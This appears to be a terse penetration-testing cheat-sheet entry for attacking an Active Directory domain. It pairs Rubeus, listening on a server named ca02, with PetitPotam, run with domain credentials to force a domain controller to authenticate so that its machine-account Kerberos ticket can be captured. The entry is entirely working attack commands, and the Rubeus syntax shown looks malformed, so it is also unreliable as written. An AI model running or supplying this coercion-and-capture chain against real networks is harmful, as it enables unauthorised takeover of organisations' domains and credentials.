Tools: 
* Rubeus
* Petitpotam

```bash
# on the ca02.domain.local - which is listener
Rubeus.exe /monitorinterval:1 /targetuser:DC-name$ /nowrap
python3 PetitPotam.py -u username -p password -d domain.local ca02.domain.local dc-name
```
